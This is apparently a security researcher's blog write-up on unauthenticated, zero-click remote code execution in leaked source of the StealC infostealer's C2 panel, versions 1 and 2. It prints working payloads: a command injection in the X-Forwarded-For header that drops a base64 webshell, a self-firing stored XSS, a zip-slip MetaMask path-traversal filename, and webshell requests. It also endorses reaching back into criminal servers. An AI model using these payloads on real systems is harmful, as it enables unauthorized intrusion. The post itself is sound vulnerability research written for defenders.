# Hacking the Stealer: Zero-Click RCE in StealC's C2 Panel (v1 and v2)

There's a particular kind of satisfaction in reading someone else's bad code, and it's multiplied when that code belongs to a piece of malware. StealC is an information stealer, the kind of thing that sits on a victim's machine, scrapes browser passwords, crypto wallets, cookies, and Discord tokens, zips it all up, and phones home to a control panel where some operator sips coffee and watches the logs roll in.

I spent a couple of weeks inside that control panel. Not a live one (I'm not in the business of touching other people's infrastructure), but the leaked source for both the v1 (1.10.0) and v2 (2.2.x) branches. And what I found is almost funny: the people selling the tool that breaks into your machine can't be bothered to secure their own.

Both versions let an attacker who has never logged in, never guessed a password, never done anything but send a few HTTP requests, run code on the panel server. Zero clicks. The operator just has to open their own dashboard, or in v2, not even that.

Let me walk you through how.

## v1: trusting a header you should never trust

Everything starts with one function and one header.

The gateway file (`api.php` in the source) is where infected bots check in. It has no session check, no authentication, nothing. It can't, because bots don't log in. Fine. But to record where a bot is connecting from, it reads the client's IP like this:

```php
function getClientIP() {
    if (array_key_exists('HTTP_X_FORWARDED_FOR', $_SERVER))
        return $_SERVER["HTTP_X_FORWARDED_FOR"];   // attacker-controlled, no validation
    ...
}
```

If you've done any web work you already feel the floor tilt. `X-Forwarded-For` is a request header. I set it. You set it. Anyone sending a request sets it to whatever they want. And this panel takes that string and treats it as gospel.

Where does the "IP" go? Two places, and both are a problem.

First, it gets baked into a filename:

```php
$zip_name = sprintf("%s_%s_%s.zip", $iso, $ip, $date_file);
```

No `basename()`, no regex, no whitelist. Then that filename is written straight into the `logs` table. The database layer is parameterized, so there's no SQL injection; the poisoned value just gets stored faithfully, which turns out to be worse, because it's stored for later use in a shell command.

That shell command lives in `downloader.php`, a little worker the panel spawns when an operator asks to download all logs as a bundle:

```php
$log_path = "../". LOGS_PATH ."/". $log["filename"];
exec("zip -q ../". LOGS_PATH ."/downloads/". $token .".zip ".$log_path);
```

There it is. The filename, which is my `X-Forwarded-For`, gets concatenated into an `exec()` string with no `escapeshellarg()`, nothing. If I put `$(...)` or backticks in that header, the shell runs it.

My favorite detail: a default StealC install doesn't even have `zip` installed. The `install.sh` only pulls in `unzip`. Doesn't matter. The shell evaluates `$(...)` *before* it ever tries to run `zip`, so the command substitution fires whether or not the binary exists. The sink doesn't care if `zip` is there.

So I send a check-in with this header:

```
X-Forwarded-For: m $(echo -n <base64 webshell> | base64 -d > /var/www/html/rce_v1.php)m
```

![Burp request: POST /api.php with X-Lab-Version: v1 and the command injection in the X-Forwarded-For header; body build=default&hwid=burp-inj; server replies 200.](stealc-blog-img/v1-burp-1-injection.webp)

*Step 1 (unauthenticated): the command injection rides in `X-Forwarded-For`, and the `$(...)` writes the webshell to `/var/www/html/rce_v1.php`. The `X-Lab-Version: v1` header just tags the request in Burp.*

The base64 decodes to a tiny PHP shell. Nothing runs yet; it just sits in the database, waiting.

### Making the operator pull the trigger for me

A command injection that needs the operator to manually export logs isn't zero-click. So I chained it with a stored XSS that fires itself.

The log table in the panel prints that same attacker-controlled IP field into the page with no output encoding at all:

```php
<td ...><?php echo $log["ip"]; ?> <br><img ... /></td>
```

Raw `echo`. No `htmlspecialchars`. So I send a second bot check-in, this time with the IP set to:

```
<img src=x onerror="document.title='XSS_RCE_FIRED';fetch('main.php?action=download_all&page=1&parse_offset=25')">
```

![Burp request: POST /api.php with X-Lab-Version: v1 and the self-firing XSS in the X-Forwarded-For header; body build=default&hwid=burp-xss; server replies 200.](stealc-blog-img/v1-burp-2-xss.webp)

*Step 2 (unauthenticated): the self-firing stored XSS goes into the same IP field. When it renders, `onerror` calls `download_all` in the operator's session.*

When the operator opens their log page, that `<img>` becomes a live DOM element. `src=x` can't load, `onerror` fires, and it quietly calls `download_all` using the operator's own session. There's no CSRF token anywhere in the panel, and the session cookie has no `HttpOnly`, no `SameSite`, nothing, so my JavaScript running in the operator's browser can do whatever the operator can do.

(One small thing that cost me an afternoon: `download_all` silently does nothing unless the request carries `parse_offset`. The panel's own JS sends it, so I just copied that. If you try this and the worker never spawns, that's why.)

The chain assembles itself:

1. **[unauth]** I send a check-in with the command-injection header. Poisoned filename lands in the DB.
2. **[unauth]** I send a check-in with the self-firing XSS in the IP field.
3. **[operator]** The operator opens their dashboard. The XSS fires in their session.
4. **[automatic]** The `onerror` fetch triggers `download_all`. The panel spawns `downloader.php`.
5. **[server-side]** The worker loops through logs, hits my poisoned filename, and `exec()` runs my `$(...)`. The webshell drops to `/var/www/html/rce_v1.php`.
6. **[unauth]** I hit `GET /rce_v1.php?0=id` and get back `uid=33(www-data)`.

![Burp request: GET /admin/main.php?action=download_all&page=1&parse_offset=25 with the operator's PHPSESSID cookie and X-Lab-Version: v1.](stealc-blog-img/v1-burp-3-download_all.png)

*Step 5: `download_all` in the operator's session, which in the real attack is driven by the XSS from step 2. It spawns the `downloader.php` worker that runs the poisoned filename through `exec()`.*

![Burp request: GET /rce_v1.php?0=id;whoami;uname -a returning BURP-RCE:uid=33(www-data) and the kernel string.](stealc-blog-img/v1-burp-4-rce.webp)

*Step 6 (unauthenticated): hitting the dropped webshell returns `uid=33(www-data)`. Code execution on the panel server, from nothing but a few HTTP requests and one operator opening their own log page.*

## v2: same root cause, a nastier sink

The v2 panel got a rewrite. Cleaner code, proper manager classes, prepared statements everywhere. And the exact same fatal mistake sitting at the bottom of it.

![v2 operator dashboard: a polished Bootstrap-style panel titled stealc_v2, with Logs/Grabber/Loader/Markers/Blocklist/Users/Builder tabs, a 7-day logs chart, disk usage and per-country log counts.](stealc-blog-img/v2-dashboard.jpg)

*v2's operator dashboard. Much nicer paint than v1, same rotten foundation underneath.*

`getClientIP()` still returns `X-Forwarded-For` with zero validation. Same header, same trust. The authors moved their furniture around and left the hole in the floor.

What changed is where the poison lands. The old command-injection sink is gone; no more `exec("zip ... $filename")`. So I had to find a new way to turn "attacker controls a string" into "attacker writes a file." The MetaMask plugin handed it to me.

### Path traversal through a wallet-stealing feature

v2 has a two-step unauthenticated flow for bots: `create` to register and get an `access_token`, then `upload_file` to send stolen data. The `upload_file` endpoint base64-decodes a `filename` and the file contents, and if the filename looks like a MetaMask plugin path, it adds the data to a zip archive using the filename *as the entry name*, untouched:

```php
$this->zip->addFromString($file_name, $file);   // entry name = raw attacker filename
```

So I can make a zip whose entry is literally named:

```
plugins\MetaMask\Chrome\Default\Local Extension Settings\../../html/rce.php
```

![Burp request: POST to the randomized gateway /accb5eb14061dbc3.php with X-Lab-Version: v2, an octet-stream body that base64-decodes to the upload_file message carrying the traversal filename; server replies 200.](stealc-blog-img/v2-burp-2-upload_file.webp)

*The `upload_file` call (unauthenticated). The base64 body decodes to `{"type":"upload_file", ...}` with the MetaMask traversal path as the filename. The gateway file is randomized (`accb5eb14061dbc3.php` here), but the attack never needed its name.*

Later, and this is the beautiful part, a server-side cron picks it up. When a bot checks in, `create` schedules a one-time `at` job for two minutes out:

```php
$atCommand = "echo \"/usr/bin/php /var/www/html/worker.php $access_token\" | at now + 2 minute";
exec($atCommand, $output, $returnVar);
```

![Burp request: POST to /accb5eb14061dbc3.php with X-Lab-Version: v2 and an octet-stream body that base64-decodes to the create message; server replies 200 with the access_token.](stealc-blog-img/v2-burp-1-create.webp)

*The `create` call (unauthenticated). It registers the bot, hands back an `access_token`, and quietly schedules the `at` job that will run `worker.php` two minutes later with no operator involved.*

The `access_token` is random hex, so that `exec` itself isn't injectable. But I don't need it to be. I just need that cron to run `worker.php` on its own, with no operator anywhere near a keyboard. Two minutes later it does, reaches the MetaMask plugin's `Unzip`, and extracts my archive with no path sanitization at all:

```php
$relativePath = substr($entry, strlen($folder));   // "../../html/rce.php"
$targetPath = $to . $relativePath;                 // /var/www/temp/<rand>/../../html/rce.php
file_put_contents($targetPath, $fileContents);     // resolves to /var/www/html/rce.php
```

`/var/www/temp/<rand>/../../html/rce.php` collapses to `/var/www/html/rce.php`. Webshell on disk.

This is cleaner than v1 in the worst way. In v1 the operator at least had to open the dashboard. In v2 nobody has to do anything. I send two unauthenticated requests, wait two minutes for the server's own scheduled job, and then:

```
GET /rce.php?cmd=id  →  uid=33(www-data)
```

![Burp request: GET /rce.php?cmd=id with X-Lab-Version: v2, response BURP-RCE-V2:uid=33(www-data).](stealc-blog-img/v2-burp-3-rce.webp)

*The payoff (unauthenticated): the webshell the server's own cron dropped returns `uid=33(www-data)`. Two requests and a two-minute wait, no clicks.*

Genuinely zero-click. The server fires its own trigger.

### And the XSS came along for the ride

The same unvalidated `X-Forwarded-For` still lands raw in `logs.ip`, and the v2 frontend renders it through a DataTables callback that drops it straight into `innerHTML` via a template literal:

```javascript
return `<h6 class="fw-semibold mb-0">${data.ip}</h6> ...`;
```

No escaping. So the moment an operator opens the Logs page, my `<img src=x onerror=...>` runs in their session. Still no CSRF token anywhere, still no `HttpOnly` on the cookie, so the XSS can steal the session cookie outright or drive the panel's authenticated "Install Update" feature, which happens to be another unsanitized zip-extraction-to-webroot primitive. Chain that behind the XSS and even the "authenticated" bug becomes unauthenticated and zero-click.

Three separate full-compromise bugs in v2, all growing out of the same root: one request header nobody validated.

## What actually went wrong here

Strip away the malware context and this is a checklist of the oldest mistakes in web security:

- **Trusting `X-Forwarded-For`.** It's a client header. It is never evidence of anything. If you log it, treat it as hostile text, because it is.
- **Building shell commands by string concatenation.** `escapeshellarg()` exists. Or better, don't shell out at all. PHP has a zip library.
- **Extracting archive entries without resolving paths.** Every "zip slip" writeup from the last decade is about exactly this. Check that the resolved target stays inside the destination directory. StealC v2 doesn't.
- **Printing user data into HTML without encoding.** `htmlspecialchars` on output. In v2's JS, don't shove untrusted strings into `innerHTML`.
- **No CSRF tokens, no cookie flags.** Any one of these would have broken the zero-click step. They have none of them.

There's a real lesson in here beyond the schadenfreude, and it's this: criminal tooling is software, written by people under deadline pressure who copy-paste from the same forums as everyone else, and it rots the same way. The folks running these panels are, more often than not, one malformed HTTP header away from losing the whole thing. For defenders and researchers, a leaked or captured C2 panel isn't just an IOC factory; it's an attack surface. These servers can be reached back through.

I'm not going to pretend I feel bad about any of it. If you build the machine that empties grandmothers' crypto wallets, and you build it on an `exec()` that trusts `X-Forwarded-For`, you don't get to complain when it faces outward.

*All testing was done against leaked source in isolated containers, through a local proxy. No live infrastructure was touched. This writeup is for defenders, researchers, and anyone who enjoys watching bad code meet its match.*

My heartfelt thanks to my dear friend Anıl Memiş for his endless support.
